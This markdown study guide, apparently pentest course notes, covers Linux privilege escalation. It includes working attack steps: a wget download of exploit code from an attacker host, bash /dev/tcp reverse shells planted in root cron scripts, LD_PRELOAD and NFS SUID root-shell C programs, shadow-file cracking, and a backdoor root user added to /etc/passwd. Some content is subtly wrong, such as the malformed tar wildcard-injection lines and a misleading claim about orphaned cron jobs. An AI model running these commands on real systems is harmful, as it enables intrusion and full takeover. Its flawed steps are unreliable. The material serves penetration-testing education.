# **1. Introduction to Privilege Escalation**
---

## **🔹 What is Privilege Escalation?**
Privilege Escalation is the process of **gaining higher privileges** on a system, typically **moving from a low-privileged user to an administrator/root account**. It **exploits vulnerabilities, design flaws, or misconfigurations** in an operating system or application.

---
## **🔹 Why is Privilege Escalation Important?**
In **real-world penetration tests**, initial access **rarely grants administrative privileges**. **Privilege escalation** is crucial because it allows an attacker to:  
✔ **Reset passwords**  
✔ **Bypass access controls** to access sensitive data  
✔ **Modify configurations** to enable persistence  
✔ **Execute administrative commands**  
✔ **Create new high-privilege users**  

---
## **🔹 Privilege Escalation Categories**
| **Type** | **Description** |
|----------|---------------|
| **Vertical Privilege Escalation** | Moving from a **lower privilege** user (e.g., normal user) to a **higher privilege** user (e.g., root/admin). |
| **Horizontal Privilege Escalation** | Accessing **another user's** account **without increasing privilege levels** (e.g., accessing another employee’s data). |

---
🚀 **Next, we’ll explore techniques for privilege escalation on Linux**

---
# **2. Enumeration**

---

## **🔍 Importance of Enumeration**

Enumeration is the first step to take after gaining access to a system. Whether access was obtained through a critical vulnerability with root privileges or via a low-privileged user account, **post-compromise enumeration is just as important as pre-compromise enumeration**. 

Unlike CTF machines, penetration testing engagements **do not end upon gaining access**—further reconnaissance is necessary to understand the environment and escalate privileges.

---

## **📌 System Identification**

### **🖥️ Hostname**
- Command:  
  ```bash
  hostname
```

- Returns the **hostname** of the target machine.
- While some hostnames may be arbitrary (`Ubuntu-3487340239`), others may provide **hints** about the system’s role (e.g., `SQL-PROD-01` for a production SQL server).

### **📄 Kernel & OS Information**

|Command|Purpose|
|---|---|
|`uname -a`|Prints **system information**, including kernel version (useful for kernel exploit research).|
|`cat /proc/version`|Retrieves **kernel version** and possible compiler details (e.g., GCC presence).|
|`cat /etc/issue`|Displays system **banner information**, which may reveal OS details.|

---

## **🔄 Process & User Enumeration**

### **🔧 Process Discovery**

#### **🖥️ `ps` - Process Status**

The `ps` command lists running processes. Key options include:

|Command|Description|
|---|---|
|`ps -A`|View all running processes.|
|`ps axjf`|View **process tree** structure.|
|`ps aux`|Show processes for all users, including owner and detached processes.|

### **🧑‍💻 User Enumeration**

|Command|Purpose|
|---|---|
|`id`|Displays the **current user’s UID, GID, and group memberships**.|
|`cat /etc/passwd`|Lists system users. This can be filtered with `grep home` to find real users.|

---

## **🌍 Environment & Privileges**

### **🌱 Environment Variables**

- Command:
    
    ```bash
    env
    ```
    
- Reveals environmental variables, including:
    - `PATH`: Can indicate if **compilers or scripting languages** (e.g., Python) are available.
    - `LD_LIBRARY_PATH`: May indicate unsafe library paths.

### **🛑 Checking Sudo Privileges**

- Command:
    
    ```bash
    sudo -l
    ```
    
- Lists **commands available for sudo execution**.
- Crucial for privilege escalation.

---

## **📁 File & Directory Enumeration**

### **📜 Listing Files and Directories**

|Command|Purpose|
|---|---|
|`ls -la`|Lists files, including **hidden** ones.|
|`find / -type f -perm 0777`|Finds **world-writable files**.|
|`find / -perm -u=s -type f 2>/dev/null`|Finds **SUID** binaries (useful for privilege escalation).|

### **🔍 Searching Files with `find`**

|Command|Description|
|---|---|
|`find . -name flag1.txt`|Search for `flag1.txt` in the current directory.|
|`find /home -name flag1.txt`|Search in `/home`.|
|`find / -type d -name config`|Search for a directory named `config`.|
|`find / -size +100M`|Find files larger than **100MB**.|

🔹 Use `2>/dev/null` to **suppress errors**.

---

## **📡 Network & Connectivity Enumeration**

### **📶 Network Interfaces**

|Command|Purpose|
|---|---|
|`ifconfig`|Shows network interfaces and IP addresses.|
|`ip route`|Displays **routing table** (potential pivoting).|

### **🔗 Active Connections**

#### **🖥️ `netstat` - Network Statistics**

|Command|Description|
|---|---|
|`netstat -a`|Shows **all** listening ports and established connections.|
|`netstat -at` / `netstat -au`|Show **TCP** / **UDP** connections.|
|`netstat -l`|List **listening** ports.|
|`netstat -s`|Show **network statistics** per protocol.|
|`netstat -tp`|Show **process ID (PID)** for each connection.|
|`netstat -ano`|Breakdown:|

- `-a`: Display all sockets
- `-n`: Do not resolve names
- `-o`: Display timers |

### **📂 Folder & File Permissions**

| Command                                 | Purpose                                |
| --------------------------------------- | -------------------------------------- |
| `find / -writable -type d 2>/dev/null`  | Find **world-writable** directories.   |
| `find / -perm -o x -type d 2>/dev/null` | Find **world-executable** directories. |

---

## **🛠️ Summary Table**

|**Command**|**Purpose**|**Notes**|
|---|---|---|
|`hostname`|Get hostname|May reveal system role.|
|`uname -a`|System info|Kernel version may expose vulnerabilities.|
|`ps aux`|List processes|Shows running processes with owner.|
|`id`|Check privileges|Lists user ID and groups.|
|`sudo -l`|Check sudo permissions|Useful for privilege escalation.|
|`ls -la`|List files|Shows hidden files and permissions.|
|`find / -perm -u=s`|Find SUID binaries|Useful for privilege escalation.|
|`ifconfig`|Network info|Shows interfaces and IP addresses.|
|`netstat -ano`|List network connections|Useful for detecting active services.|

🔹 **Understanding enumeration techniques is crucial** for discovering **privilege escalation paths** and **further compromise of a system**.

---
# **3. Automated Enumeration Tools**

---

## **🛠️ Importance of Automated Enumeration**

Several tools can help save time during the **enumeration process** by automating the discovery of **privilege escalation vectors**. However, these tools should be used as a **supplementary approach**, as they may **miss certain misconfigurations**.

The **availability of these tools** depends on the target system’s environment. For instance:

- If **Python** is not installed, tools written in Python **will not run**.
- Some tools require **specific dependencies** to function correctly.

Being familiar with **multiple tools** instead of relying on a single one is recommended.

---

## **🚀 Popular Linux Enumeration Tools**

|**Tool**|**Description**|**GitHub Repository**|
|---|---|---|
|**LinPEAS**|Powerful privilege escalation scanner for **Linux** environments. Identifies **SUID files, writable files, misconfigurations, and kernel exploits**.|[LinPEAS](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite/tree/master/linPEAS)|
|**LinEnum**|Automates the process of **enumerating potential privilege escalation vectors** in Linux.|[LinEnum](https://github.com/rebootuser/LinEnum)|
|**LES (Linux Exploit Suggester)**|Suggests **potential kernel exploits** based on system version and known vulnerabilities.|[LES](https://github.com/mzet-/linux-exploit-suggester)|
|**Linux Smart Enumeration (LSE)**|A more interactive and categorized **enumeration tool** for Linux privilege escalation.|[Linux Smart Enumeration](https://github.com/diego-treitos/linux-smart-enumeration)|
|**Linux Privilege Checker**|Scans for **common privilege escalation misconfigurations**.|[Linux Priv Checker](https://github.com/linted/linuxprivchecker)|

---

## **🛠️ Summary Table**

|**Enumeration Strategy**|**Tool**|**Purpose**|
|---|---|---|
|**General Enumeration**|LinPEAS, LinEnum, LSE|Identify **misconfigurations** and **exploitable settings**.|
|**Kernel Exploits**|LES|Suggest **kernel-based privilege escalation** paths.|
|**SUID, Writable Files**|LinPEAS, Linux Priv Checker|Detect **SUID binaries** and **world-writable directories**.|

🔹 **Automated tools can significantly speed up enumeration**, but manual verification is always necessary to ensure completeness.

---
# **4. Kernel Exploits for Privilege Escalation**

---

## **🔺 Understanding Kernel Exploits**

Privilege escalation ideally results in **root privileges**. This can be achieved by:

1. **Exploiting an existing vulnerability**.
2. **Accessing another user account** with more privileges.

Unless a **single vulnerability grants root access**, privilege escalation usually relies on **misconfigurations and lax permissions**.

### **🔹 Why Kernel Exploits Work**

- The **kernel** manages system communication between hardware and applications.
- Since the kernel requires **high privileges**, exploiting it can lead to **full system control**.

---

## **🛠️ Kernel Exploit Methodology**

The general approach to exploiting a vulnerable kernel follows these steps:

1. **Identify the Kernel Version**
    
    ```bash
    uname -a
    cat /proc/version
    ```
    
2. **Search for Known Exploits**
    - **Exploit-DB**: [https://www.exploit-db.com](https://www.exploit-db.com/)
    - **CVE Details**: [https://www.cvedetails.com](https://www.cvedetails.com/)
    - **SearchSploit** (local Exploit-DB tool):
        
        ```bash
        searchsploit linux kernel <version>
        ```
        
    - **Linux Exploit Suggester (LES)**:
        
        ```bash
        ./linux-exploit-suggester.sh
        ```
        
3. **Download and Transfer the Exploit**
    - Use Python’s SimpleHTTPServer:
        
        ```bash
        python3 -m http.server 8080
        ```
        
    - Transfer it to the target system using `wget`:
        
        ```bash
        wget http://<attacker-IP>:8080/exploit.c
        ```
        
4. **Compile and Run the Exploit**
    - If it's a C-based exploit:
        
        ```bash
        gcc exploit.c -o exploit && chmod +x exploit
        ./exploit
        ```
        

---

## **📌 Research Sources for Kernel Exploits**

|**Source**|**Purpose**|
|---|---|
|[Exploit-DB](https://www.exploit-db.com/)|Public database of known exploits.|
|[CVE Details](https://www.cvedetails.com/)|Security vulnerability tracking database.|
|[SearchSploit](https://www.exploit-db.com/searchsploit)|Offline exploit search tool for Kali Linux.|
|[Linux Exploit Suggester](https://github.com/mzet-/linux-exploit-suggester)|Suggests possible kernel exploits.|

---

## **⚠️ Kernel Exploitation Risks & Considerations**

1. **System Crashes** – A failed kernel exploit may **crash the system**.
2. **Scope Restrictions** – Ensure **kernel exploits are allowed** within the penetration test scope.
3. **Understanding the Exploit** – Some exploits:
    - Modify system files permanently.
    - Introduce security risks **even after exploitation**.
4. **Exploit Interaction** – Some exploits require **manual input** to execute successfully.

🔹 **Always review exploit code before execution** to understand its impact.

---

## **🛠️ Summary Table**

|**Step**|**Command/Tool**|**Purpose**|
|---|---|---|
|**Check Kernel Version**|`uname -a` / `cat /proc/version`|Identify kernel vulnerabilities.|
|**Find Exploits**|`searchsploit linux kernel <version>`|Look for **known kernel exploits**.|
|**Exploit Transfer**|`python3 -m http.server 8080`|Host exploit files for download.|
|**Exploit Compilation**|`gcc exploit.c -o exploit`|Compile the exploit before execution.|
|**Exploit Execution**|`./exploit`|Run the compiled exploit.|

🔹 **Kernel exploits can be powerful but risky**—always ensure proper assessment before execution.

---
# **5. Privilege Escalation via Sudo Misconfigurations**

---

## **🔺 Understanding Sudo Privileges**

By default, the `sudo` command allows users to **run programs with root privileges**. However, **system administrators may grant limited sudo access** to specific programs while restricting full root access.

For example:

- A **junior SOC analyst** may be allowed to run `nmap` as root but **not have full sudo access**.

Users can **check their sudo privileges** with:

```bash
sudo -l
```

🔹 **GTFOBins** ([https://gtfobins.github.io/](https://gtfobins.github.io/)) is a valuable resource for finding ways to **exploit programs with sudo permissions**.

---

## **🛠️ Leveraging Application Functions**

Some programs with **sudo rights** may not have direct exploits but can still be **misused**.  
For instance, the **Apache2 server** has an option that **loads an alternate configuration file**:

```bash
sudo apache2 -f /etc/shadow
```

This results in an **error message exposing the first line** of `/etc/shadow`, leaking **hashed passwords**.

---

## **🔧 LD_PRELOAD Exploitation**

### **🔍 What is LD_PRELOAD?**

`LD_PRELOAD` is an environment variable that allows a program to **load shared libraries before execution**. If **"env_keep"** is enabled in the sudo configuration, it can be abused to escalate privileges.

### **📌 Steps to Exploit LD_PRELOAD**

1. **Check if LD_PRELOAD is allowed**
    
    ```bash
    sudo -l
    ```
    
    Look for `env_keep+=LD_PRELOAD`.
    
2. **Create a malicious shared object file**  
    Save the following **C code** as `shell.c`:
    
    ```c
    #include <stdio.h>
    #include <sys/types.h>
    #include <stdlib.h>
    
    void _init() {
        unsetenv("LD_PRELOAD");
        setgid(0);
        setuid(0);
        system("/bin/bash");
    }
    ```
    
3. **Compile the shared object file**
    
    ```bash
    gcc -fPIC -shared -o shell.so shell.c -nostartfiles
    ```
    
4. **Execute the program with LD_PRELOAD**
    
    ```bash
    sudo LD_PRELOAD=/home/user/shell.so find
    ```
    
    This **spawns a root shell**.
    

---

## **🛠️ Summary Table**

|**Privilege Escalation Vector**|**Command/Technique**|**Purpose**|
|---|---|---|
|**Check sudo permissions**|`sudo -l`|List **allowed sudo commands**.|
|**Exploit sudo misconfigurations**|`sudo apache2 -f /etc/shadow`|Leak **shadow file contents**.|
|**LD_PRELOAD exploit**|`sudo LD_PRELOAD=/home/user/shell.so find`|Spawn a **root shell**.|

🔹 **Sudo misconfigurations provide easy privilege escalation paths**—always check `sudo -l` for exploitable commands.

---

# **6. Privilege Escalation via SUID and SGID Binaries**

---

## **🔺 Understanding SUID and SGID**

Linux privilege controls rely on **user and file interaction permissions**.  
Files typically have **read, write, and execute** permissions assigned to users, groups, and others.

However, **SUID (Set-User ID) and SGID (Set-Group ID) bits modify this behavior**:

- **SUID**: The file executes with the **owner’s privileges**, regardless of the executing user.
- **SGID**: The file executes with the **group’s privileges**, rather than the user’s.

### **🔍 Identifying SUID and SGID Binaries**

Find **SUID** binaries:

```bash
find / -type f -perm -04000 -ls 2>/dev/null
```

Find **SGID** binaries:

```bash
find / -type f -perm -02000 -ls 2>/dev/null
```

🔹 **GTFOBins** ([https://gtfobins.github.io](https://gtfobins.github.io/)) provides a **pre-filtered list of SUID binaries** known to be exploitable:  
[https://gtfobins.github.io/#+suid](https://gtfobins.github.io/#+suid)

---

## **🛠️ Exploiting SUID Binaries for Privilege Escalation**

### **📌 Example: Exploiting Nano with SUID**

If `nano` has the **SUID bit set**, it can be used to escalate privileges.

#### **🔹 Step 1: Reading /etc/shadow**

Since `nano` is running as **root**, we can read sensitive files:

```bash
nano /etc/shadow
```

This exposes **hashed passwords**, which can be cracked using `unshadow` and `John the Ripper`.

#### **🔹 Step 2: Cracking /etc/shadow with John the Ripper**

Extract hashes:

```bash
unshadow passwd.txt shadow.txt > passwords.txt
```

Crack them using a wordlist:

```bash
john --wordlist=/usr/share/wordlists/rockyou.txt passwords.txt
```

For a **detailed guide**, visit [TryHackMe - John The Ripper](https://tryhackme.com/room/johntheripper0).

---

## **🔑 Adding a New Root User via /etc/passwd**

Instead of cracking passwords, a **new privileged user** can be added to `/etc/passwd`.

### **📌 Step 1: Generate a New Password Hash**

```bash
openssl passwd -1 -salt randomsalt mypassword
```

This outputs a **hashed password**, which will be used in `/etc/passwd`.

### **📌 Step 2: Add a New Root User**

Using `nano`, add the following line to `/etc/passwd`:

```bash
exploituser:$1$randomsalt$hashedpassword:0:0:root:/root:/bin/bash
```

- `0:0` assigns **root privileges** to the new user.
- `/bin/bash` grants **a root shell**.

### **📌 Step 3: Switch to the New User**

```bash
su exploituser
```

If done correctly, this will provide **root access**.

---

## **🛠️ Summary Table**

|**Privilege Escalation Vector**|**Command/Technique**|**Purpose**|
|---|---|---|
|**Find SUID binaries**|`find / -type f -perm -04000 -ls 2>/dev/null`|Locate **SUID-enabled executables**.|
|**Find SGID binaries**|`find / -type f -perm -02000 -ls 2>/dev/null`|Locate **SGID-enabled executables**.|
|**Read sensitive files**|`nano /etc/shadow`|Exposes **hashed passwords**.|
|**Crack passwords**|`john --wordlist=rockyou.txt passwords.txt`|Decrypts **hashed passwords**.|
|**Add a new root user**|`nano /etc/passwd`|Grants **root access** via new user.|

🔹 **SUID and SGID misconfigurations are common privilege escalation vectors**—always check for them during post-exploitation.

---
# **7. Privilege Escalation via Capabilities**

---

## **🔺 Understanding Capabilities in Linux**

In Linux, **Capabilities** provide **granular privilege control** over specific binaries without granting full **root privileges**.  
Instead of assigning **SUID permissions**, system administrators can **grant specific privileges** to certain binaries.

For example:

- A **SOC analyst** may need to use a tool that requires **socket connections**.
- Instead of **giving full sudo/root access**, the administrator can **assign capabilities** to the binary.

🔹 The **man page for capabilities** provides detailed usage information:

```bash
man capabilities
```

---

## **🛠️ Identifying Binaries with Capabilities**

### **🔍 Checking Enabled Capabilities**

Use the `getcap` command to list binaries with assigned capabilities:

```bash
getcap -r / 2>/dev/null
```

- The `-r` flag recursively scans directories.
- `2>/dev/null` suppresses **permission errors**.

🔹 **GTFOBins** ([https://gtfobins.github.io](https://gtfobins.github.io/)) maintains a **list of privilege escalation techniques** for binaries with special capabilities.

---

## **🔑 Exploiting Capabilities for Privilege Escalation**

### **📌 Example: Exploiting Vim with Capabilities**

If `vim` has capabilities set, it can be exploited to **gain root privileges**.

#### **🔹 Step 1: Identify Vim with Capabilities**

Run:

```bash
getcap -r / 2>/dev/null
```

If `vim` appears in the output, it may have elevated privileges.

#### **🔹 Step 2: Exploit Vim to Gain a Root Shell**

```bash
vim -c ':py3 import os; os.setuid(0); os.setgid(0); os.system("/bin/bash")'
```

If successful, this will **spawn a root shell**.

---

## **🛠️ Summary Table**

|**Privilege Escalation Vector**|**Command/Technique**|**Purpose**|
|---|---|---|
|**List capabilities**|`getcap -r / 2>/dev/null`|Find **binaries with elevated capabilities**.|
|**Exploit Vim**|`vim -c ':py3 import os; os.setuid(0); os.setgid(0); os.system("/bin/bash")'`|Gain **root access via Vim**.|

🔹 **Capabilities provide an alternative privilege escalation vector** when **SUID and sudo misconfigurations** are absent.

---
# **8. Privilege Escalation via Cron Jobs**

---

## **🔺 Understanding Cron Jobs**

**Cron jobs** are scheduled tasks that execute scripts or binaries at predefined intervals.  
They **run with the privileges of their owners**, making them a **potential privilege escalation vector** when misconfigured.

### **🔍 Why Are Cron Jobs a Risk?**

If a **cron job owned by root** executes a **user-modifiable script**, the modified script will execute with **root privileges**.

---

## **🛠️ Identifying and Exploiting Cron Jobs**

### **🔍 Checking System-Wide Cron Jobs**

System-wide cron jobs are stored in `/etc/crontab` and can be **read by any user**:

```bash
cat /etc/crontab
```

Each **user on the system** has their own crontab, which can be listed using:

```bash
crontab -l
```

---

## **🔑 Exploiting Writable Cron Job Scripts**

### **📌 Example: Modifying a Root-Owned Cron Job**

A cron job runs **backup.sh** every minute:

```bash
* * * * * root /usr/local/bin/backup.sh
```

If **backup.sh** is writable by our user:

```bash
ls -la /usr/local/bin/backup.sh
```

We can modify it to create a **reverse shell**:

```bash
echo "bash -i >& /dev/tcp/<attacker-IP>/4444 0>&1" > /usr/local/bin/backup.sh
chmod +x /usr/local/bin/backup.sh
```

### **📌 Step 1: Start a Listener on the Attacker Machine**

```bash
nc -lvnp 4444
```

When the cron job executes **backup.sh**, it will **connect back to our listener with root privileges**.

---

## **📂 Exploiting Orphaned Cron Jobs**

### **🔍 Identifying Orphaned Cron Jobs**

Sometimes, **cron jobs reference deleted scripts**, but the cron job itself still exists:

```bash
cat /etc/crontab
```

Example:

```bash
* * * * * root antivirus.sh
```

If `antivirus.sh` was **deleted**, but the cron job remains, **we can create a script with the same name**:

```bash
echo "bash -i >& /dev/tcp/<attacker-IP>/4444 0>&1" > ~/antivirus.sh
chmod +x ~/antivirus.sh
```

Since the script is missing, **cron will search for it in user-accessible directories**, allowing privilege escalation.

---

## **📌 Wildcard Exploitation in Cron Jobs**

Some cron jobs execute commands with **wildcards**, allowing **command injection**.

For example, if `tar` is used in a scheduled task:

```bash
tar -cvf /backup.tar *
```

We can create a **malicious file**:

```bash
echo "chmod u+s /bin/bash" > /home/user/--checkpoint=1
echo "chmod u+s /bin/bash" > /home/user/--checkpoint-action=exec=sh shell.sh
```

This **modifies the cron job behavior** and grants **root privileges**.

---

## **🛠️ Summary Table**

|**Privilege Escalation Vector**|**Command/Technique**|**Purpose**|
|---|---|---|
|**List system-wide cron jobs**|`cat /etc/crontab`|Identify **root-owned scheduled tasks**.|
|**List user-specific cron jobs**|`crontab -l`|Find **user-writable cron jobs**.|
|**Modify writable cron job scripts**|`echo "bash -i >& /dev/tcp/<IP>/4444 0>&1" > /usr/local/bin/backup.sh`|Replace **script execution** with a reverse shell.|
|**Orphaned cron job exploitation**|`echo "bash -i >& /dev/tcp/<IP>/4444 0>&1" > ~/antivirus.sh`|Exploit **cron jobs referencing deleted scripts**.|
|**Wildcard exploitation in cron jobs**|`echo "chmod u+s /bin/bash" > /home/user/--checkpoint=1`|Inject **commands via wildcard processing**.|

🔹 **Cron jobs are a common privilege escalation vector**—always check for **writable scripts, orphaned jobs, and wildcard abuse**.

---
# **9. Privilege Escalation via Misconfigured PATH Variable**

---

## **🔺 Understanding PATH-Based Exploits**

The **PATH** variable in Linux defines the directories where the system searches for executables.  
If a **writable folder** is present in the **PATH**, a **malicious executable** can be placed inside it to hijack the execution of a legitimate binary.

### **🔍 Key Questions Before Exploitation**

1. **What folders are listed in `$PATH`?**
    
    ```bash
    echo $PATH
    ```
    
2. **Does the current user have write access to any of these folders?**
    
    ```bash
    find / -writable 2>/dev/null
    ```
    
3. **Can the `$PATH` variable be modified?**
    
    ```bash
    export PATH=/tmp:$PATH
    ```
    
4. **Is there a script or application that relies on an unqualified binary name?**

---

## **🛠️ Exploiting PATH Vulnerabilities**

### **📌 Step 1: Identifying Writable Directories in PATH**

List writable directories:

```bash
find / -writable 2>/dev/null | cut -d "/" -f 2,3 | grep -v proc | sort -u
```

This removes `/proc` entries to clean the output.

If a **writable directory** exists in `$PATH`, it can be used to place **a malicious script or binary**.

### **📌 Step 2: Creating a Malicious Binary**

Assuming **/tmp** is writable but not in PATH, we **add it to PATH**:

```bash
export PATH=/tmp:$PATH
```

Now, the system will **search /tmp first** when executing commands.

Create a **malicious binary** that spawns a root shell:

```bash
cp /bin/bash /tmp/thm
chmod +x /tmp/thm
```

If a **root-owned script** calls `thm`, it will **execute our version** in `/tmp` with root privileges.

---

## **🔑 Example: Hijacking a SUID Binary**

If a **SUID script** executes an unqualified command (`thm`):

```bash
#!/bin/bash
thm
```

This script will **search for "thm" in PATH**.

Since we placed a **malicious "thm" in /tmp**, it will be executed **as root**:

```bash
/tmp/thm
```

If successful, this **grants a root shell**.

---

## **🛠️ Summary Table**

|**Privilege Escalation Vector**|**Command/Technique**|**Purpose**|
|---|---|---|
|**Check PATH variable**|`echo $PATH`|Identify **search paths** for executables.|
|**Find writable directories**|`find / -writable 2>/dev/null`|Locate **writable** folders.|
|**Modify PATH**|`export PATH=/tmp:$PATH`|Add **a writable directory** to PATH.|
|**Create a malicious binary**|`cp /bin/bash /tmp/thm && chmod +x /tmp/thm`|Hijack **binary execution**.|
|**Execute hijacked binary**|`/tmp/thm`|Gain **root access** if executed by a SUID script.|

🔹 **Misconfigured PATH variables can be a powerful privilege escalation vector**—always check for **writable directories in PATH**.

---
# **10. Privilege Escalation via Remote Services and Shared Folders**

---

## **🔺 Beyond Local Exploits: Remote Privilege Escalation**

Privilege escalation vectors are not **limited to internal access**.  
**Remote management interfaces** and **network shares** can provide **root access** under certain conditions.

### **🔍 Common Remote Privilege Escalation Vectors**

1. **SSH Private Keys**:
    - Finding a **root user's private SSH key** allows **direct root login**.
2. **Telnet Misconfigurations**:
    - Some systems **expose Telnet** with weak authentication.
3. **Misconfigured Network Services**:
    - Network **backup systems** or **NFS shares** may allow **unauthorized root access**.

---

## **🛠️ Exploiting NFS Misconfigurations**

### **🔍 Checking for NFS Shares**

The **NFS (Network File System)** configuration is stored in:

```bash
cat /etc/exports
```

Example:

```
/mnt/nfs *(rw,sync,no_root_squash)
```

🔹 **Key Risk: "no_root_squash" Option**

- By default, NFS **strips root privileges** from users.
- If **"no_root_squash"** is enabled, **root privileges remain intact**.

---

## **🔑 Exploiting NFS for Privilege Escalation**

### **📌 Step 1: Enumerate Mountable NFS Shares**

```bash
showmount -e <target-IP>
```

This lists **exported NFS shares**.

### **📌 Step 2: Mount the NFS Share**

```bash
mount -o rw <target-IP>:/mnt/nfs /mnt
```

This allows **full read/write access** to the shared directory.

### **📌 Step 3: Create an SUID Binary**

A simple C program (`nfs.c`) that spawns a **root shell**:

```c
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    setuid(0);
    setgid(0);
    system("/bin/bash");
    return 0;
}
```

### **📌 Step 4: Compile and Set SUID Bit**

```bash
gcc nfs.c -o /mnt/nfs/nfs_exploit
chmod +x /mnt/nfs/nfs_exploit
chmod u+s /mnt/nfs/nfs_exploit
```

### **📌 Step 5: Execute on Target System**

Since NFS syncs automatically, the **binary appears on the target**:

```bash
/mnt/nfs/nfs_exploit
```

This **spawns a root shell**.

---

## **🛠️ Summary Table**

|**Privilege Escalation Vector**|**Command/Technique**|**Purpose**|
|---|---|---|
|**Check NFS shares**|`cat /etc/exports`|Identify **no_root_squash misconfiguration**.|
|**Enumerate NFS shares**|`showmount -e <target-IP>`|List **mountable shares**.|
|**Mount NFS share**|`mount -o rw <target-IP>:/mnt/nfs /mnt`|Gain **read/write access**.|
|**Compile an SUID binary**|`gcc nfs.c -o /mnt/nfs/nfs_exploit`|Create a **root shell executable**.|
|**Execute on target**|`/mnt/nfs/nfs_exploit`|Gain **root access**.|

🔹 **Network-based privilege escalation is often overlooked**—check **NFS, SSH keys, and Telnet misconfigurations** for easy root access.

---
